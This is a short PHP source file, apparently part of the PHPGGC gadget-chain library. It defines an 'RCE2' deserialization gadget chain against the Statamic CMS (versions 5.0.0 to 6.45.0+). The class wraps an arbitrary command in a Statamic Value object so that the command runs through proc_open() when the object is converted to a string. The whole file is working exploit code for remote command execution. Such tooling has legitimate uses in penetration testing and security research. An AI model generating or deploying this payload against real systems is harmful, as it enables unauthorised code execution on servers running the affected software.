<?php

namespace GadgetChain\Statamic;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '5.0.0 <= 6.45.0+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through proc_open() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Statamic\Fields\Value($parameters['command']);
    }
}
